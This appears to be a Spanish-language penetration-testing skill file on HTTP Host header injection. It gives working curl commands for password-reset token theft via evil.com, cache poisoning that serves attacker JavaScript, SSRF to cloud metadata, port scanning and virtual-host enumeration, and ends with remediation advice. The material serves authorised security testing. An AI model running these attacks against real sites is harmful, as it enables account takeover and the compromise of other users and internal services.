---
name: pruebas-de-inyeccion-de-encabezado-host
description: Prueba aplicaciones web en busca de vulnerabilidades de inyección de
  encabezado HTTP Host para identificar envenenamiento de restablecimiento de contraseña,
  envenenamiento de caché web, SSRF y manipulación del enrutamiento de hosts virtuales.
domain: cybersecurity
subdomain: web-application-security
tags:
- inyeccion-de-encabezado-host
- envenenamiento-de-restablecimiento-de-contrasena
- envenenamiento-de-cache
- host-virtual
- seguridad-web
- manipulacion-de-encabezados
- ssrf
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---

# Pruebas de inyección de encabezado Host

## Cuándo utilizar
- Al probar la funcionalidad de restablecimiento de contraseña en busca de robo de tokens mediante manipulación de Host
- Durante la evaluación del comportamiento de caché web influido por valores del encabezado Host
- Al probar el enrutamiento de hosts virtuales y el procesamiento de solicitudes en el servidor
- Durante pruebas de penetración de aplicaciones detrás de proxies inversos o balanceadores de carga
- Al evaluar el potencial de SSRF mediante manipulación del encabezado Host

## Requisitos previos
- Burp Suite para interceptar y modificar encabezados Host
- Comprensión del papel del encabezado HTTP Host en el alojamiento virtual y el enrutamiento
- Conocimiento de encabezados de host alternativos (`X-Forwarded-Host`, `X-Host`, `X-Original-URL`)
- Acceso a un dominio controlado por el atacante para recibir solicitudes envenenadas
- Burp Collaborator o interact.sh para detección fuera de banda
- Múltiples cuentas de prueba para pruebas de restablecimiento de contraseña

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o sin permiso por escrito para probar es ilegal y puede violar leyes de fraude informático.

## Flujo de trabajo

### Paso 1 — Probar inyección básica de encabezado Host
```bash
# Supply arbitrary Host header
curl -H "Host: evil.com" http://target.com/ -v
# Check if application reflects evil.com in response

# Double Host header
curl -H "Host: target.com" -H "Host: evil.com" http://target.com/ -v

# Host header with port injection
curl -H "Host: target.com:evil.com" http://target.com/ -v
curl -H "Host: target.com:@evil.com" http://target.com/ -v

# Absolute URL with different Host
curl --request-target "http://target.com/" -H "Host: evil.com" http://target.com/ -v

# Check for different virtual host access
curl -H "Host: admin.target.com" http://target.com/ -v
curl -H "Host: internal.target.com" http://target.com/ -v
curl -H "Host: localhost" http://target.com/ -v
```

### Paso 2 — Probar envenenamiento de restablecimiento de contraseña
```bash
# Trigger password reset with modified Host header
# The reset link may use the Host header value in the URL
curl -X POST http://target.com/forgot-password \
  -H "Host: evil.com" \
  -d "email=victim@target.com"
# If reset email contains: http://evil.com/reset?token=xxx
# Attacker receives the token when victim clicks the link

# Try X-Forwarded-Host for password reset poisoning
curl -X POST http://target.com/forgot-password \
  -H "X-Forwarded-Host: evil.com" \
  -d "email=victim@target.com"

# Port-based injection in reset URL
curl -X POST http://target.com/forgot-password \
  -H "Host: target.com:80@evil.com" \
  -d "email=victim@target.com"

# Test with various forwarding headers
for header in "X-Forwarded-Host" "X-Host" "X-Original-URL" "X-Rewrite-URL" "X-Forwarded-Server" "Forwarded"; do
  curl -X POST http://target.com/forgot-password \
    -H "$header: evil.com" \
    -d "email=victim@target.com"
  echo "Tested: $header"
done
```

### Paso 3 — Probar envenenamiento de caché web mediante encabezado Host
```bash
# If caching layer uses URL (without Host) as cache key:
# Poison cache with modified Host header
curl -H "Host: evil.com" http://target.com/ -v
# If response is cached and contains evil.com links
# All subsequent users receive poisoned content

# Test with X-Forwarded-Host for cache poisoning
curl -H "X-Forwarded-Host: evil.com" http://target.com/login -v
# Check X-Cache header to see if response was cached

# Verify cache poisoning
curl http://target.com/login -v
# If response still contains evil.com, cache is poisoned

# Poison JavaScript URLs in cached pages
curl -H "X-Forwarded-Host: evil.com" http://target.com/
# If page loads: <script src="//evil.com/static/app.js">
# Attacker serves malicious JavaScript to all users
```

### Paso 4 — Probar SSRF mediante encabezado Host
```bash
# Backend may use Host header to make internal requests
curl -H "Host: internal-api.target.local" http://target.com/api/proxy

# Access cloud metadata via Host header
curl -H "Host: 169.254.169.254" http://target.com/

# Internal port scanning
for port in 80 443 8080 8443 3000 5000 9200; do
  curl -H "Host: 127.0.0.1:$port" http://target.com/ -o /dev/null -w "%{http_code}" -s
  echo " - Port $port"
done

# SSRF via absolute URL
curl --request-target "http://internal-server/" -H "Host: internal-server" http://target.com/
```

### Paso 5 — Probar enumeración de hosts virtuales
```bash
# Enumerate virtual hosts
for vhost in admin staging dev test api internal backend; do
  status=$(curl -H "Host: $vhost.target.com" http://target.com/ -o /dev/null -w "%{http_code}" -s)
  size=$(curl -H "Host: $vhost.target.com" http://target.com/ -o /dev/null -w "%{size_download}" -s)
  echo "$vhost.target.com - Status: $status, Size: $size"
done

# Check default virtual host behavior
curl -H "Host: nonexistent.target.com" http://target.com/ -v
# Compare with legitimate host response

# Access internal admin panels via virtual host
curl -H "Host: admin" http://target.com/
curl -H "Host: management.internal" http://target.com/
```

### Paso 6 — Probar ataques de estado de conexión
```bash
# HTTP/1.1 connection reuse attack
# Send legitimate first request, then inject Host header on subsequent request
# Use Burp Repeater with "Update Content-Length" and manual Connection: keep-alive

# In Burp Repeater, send grouped request:
# Request 1 (legitimate):
# GET / HTTP/1.1
# Host: target.com
# Connection: keep-alive
#
# Request 2 (injected):
# GET /admin HTTP/1.1
# Host: internal.target.com

# Test with HTTP Request Smuggling combined
# If front-end validates Host but back-end doesn't:
# Smuggle request with modified Host header
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| Encabezado Host | Encabezado HTTP que especifica el host virtual destino para la solicitud |
| Envenenamiento de restablecimiento | Inyectar Host para que los correos de restablecimiento contengan URLs controladas por el atacante |
| Envenenamiento de caché | Envenenar la caché CDN con respuestas que contienen un host controlado por el atacante |
| Enrutamiento de host virtual | Servidor web que usa el encabezado Host para enrutar solicitudes a diferentes aplicaciones |
| X-Forwarded-Host | Encabezado alternativo usado por proxies que puede sobrescribir el encabezado Host |
| Ataque de estado de conexión | Explotación de conexiones persistentes para enviar solicitudes con distintos valores Host |
| Resolución de Host en servidor | Código backend que usa el encabezado Host para generar URLs y redirecciones |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| Burp Suite | Proxy HTTP para manipulación y análisis de encabezados Host |
| Burp Collaborator | Detección fuera de banda para SSRF mediante encabezado Host |
| ffuf | Fuerza bruta de hosts virtuales con encabezados Host personalizados |
| gobuster vhost | Modo de enumeración de hosts virtuales |
| Nuclei | Escaneo basado en plantillas para inyección de encabezado Host |
| param-miner | Extensión de Burp para descubrir encabezados relacionados con Host sin clave |

## Escenarios comunes

1. **Robo de token de restablecimiento** — Envenenar el encabezado Host durante el restablecimiento de contraseña para que la víctima haga clic en un enlace que apunte al servidor del atacante y filtre el token
2. **Envenenamiento de caché web** — Inyectar encabezado Host para almacenar en caché respuestas con URLs de JavaScript controladas por el atacante, logrando XSS almacenado para todos los usuarios
3. **Acceso a panel interno** — Enumerar y acceder a paneles de administración internos mediante manipulación de hosts virtuales
4. **SSRF a metadatos de la nube** — Usar el encabezado Host para redirigir solicitudes del servidor a endpoints de metadatos en la nube
5. **Omisión de enrutamiento** — Omitir controles de acceso manipulando Host para enrutar solicitudes a instancias backend desprotegidas

## Formato de salida

```
## Host Header Injection Report
- **Target**: http://target.com
- **Reverse Proxy**: Nginx
- **Backend**: Apache/PHP

### Findings
| # | Technique | Header | Impact | Severity |
|---|-----------|--------|--------|----------|
| 1 | Password Reset Poisoning | Host: evil.com | Token theft | Critical |
| 2 | Cache Poisoning | X-Forwarded-Host: evil.com | Stored XSS | High |
| 3 | Virtual Host Access | Host: admin.target.com | Admin panel exposure | High |
| 4 | SSRF | Host: 169.254.169.254 | Metadata access | Critical |

### Remediation
- Validate Host header against a whitelist of expected values
- Do not use Host header for generating URLs in password reset emails
- Configure web server to reject requests with unrecognized Host values
- Set absolute URLs in application configuration instead of deriving from Host
```
